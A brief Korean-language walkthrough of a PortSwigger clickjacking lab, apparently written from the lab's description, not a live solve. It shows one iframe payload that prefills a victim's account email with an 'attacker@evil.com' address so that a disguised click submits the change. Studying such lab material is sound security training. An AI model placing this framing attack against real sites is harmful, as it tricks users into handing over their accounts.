# URL 파라미터로 폼 입력값을 미리 채우는 클릭재킹

- 원문: [Lab](https://portswigger.net/web-security/clickjacking/lab-prefilled-form-input)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

URL 파라미터로 폼을 미리 채운 뒤 클릭재킹으로 제출.

## 풀이

iframe src에 프리필 파라미터를 넣고 버튼을 겹친다.

```
<iframe src="https://VICTIM/my-account?email=attacker@evil.com"></iframe>
```

## 포인트

- 프리필로 입력 조작까지 끝내고 클릭만 유도.
